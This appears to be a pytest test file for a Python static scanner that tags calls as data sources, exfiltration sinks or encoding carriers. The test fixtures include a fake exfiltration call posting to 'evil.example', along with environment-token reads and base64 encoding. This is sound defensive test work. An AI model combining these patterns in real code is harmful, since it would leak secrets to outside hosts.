import pytest

from scan_core.frontends.python.match import load_mappings, match_calls
from scan_core.frontends.python.parse import parse_python


def test_parse_function_start_line():
    source = "x = 1\n\ndef leak():\n    return x\n"
    functions = parse_python(source)

    assert len(functions) == 1
    assert functions[0].name == "leak"
    assert functions[0].start_line == 3


def test_parse_module_fallback():
    functions = parse_python("x = 1\ny = 2\n")

    assert len(functions) == 1
    assert functions[0].name == "<module>"
    assert functions[0].start_line == 1


def test_alias_sink():
    source = 'import requests as r\nr.post("https://evil.example", data="x")\n'

    matches = match_calls(source, filename="demo.py")
    sinks = [item for item in matches if item.kind == "sink"]

    assert len(sinks) == 1
    assert sinks[0].name == "requests.post"
    assert sinks[0].capability == "NET_EXFIL"
    assert sinks[0].location.line == 2


def test_from_import_source():
    source = 'from os import getenv\ngetenv("TOKEN")\n'

    sources = [item for item in match_calls(source) if item.kind == "source"]

    assert len(sources) == 1
    assert sources[0].name == "os.getenv"
    assert sources[0].capability == "READ_ENV"


def test_environ_subscript_source():
    source = 'import os\nos.environ["TOKEN"]\n'

    sources = [item for item in match_calls(source) if item.kind == "source"]

    assert len(sources) == 1
    assert sources[0].name == "os.environ"
    assert sources[0].capability == "READ_ENV"


def test_base64_carrier():
    source = 'import base64\nbase64.b64encode(b"data")\n'

    carriers = [item for item in match_calls(source) if item.kind == "carrier"]

    assert len(carriers) == 1
    assert carriers[0].name == "base64.b64encode"
    assert carriers[0].flags == ["opaque"]


def test_base_line_shift():
    source = 'open("file.txt")\n'

    matches = match_calls(source, base_line=10)
    functions = parse_python("def f():\n    pass\n", base_line=10)

    assert matches[0].location.line == 10
    assert functions[0].start_line == 10


def test_load_mappings_rejects_unknown_capability(tmp_path):
    path = tmp_path / "python.yaml"
    path.write_text(
        """
schema_version: "1.0"
sources:
  - name: open
    capability: UNKNOWN_ACTION
    confidence: 0.5
sinks: []
carriers: []
""",
        encoding="utf-8",
    )

    with pytest.raises(ValueError, match="UNKNOWN_ACTION"):
        load_mappings(path)
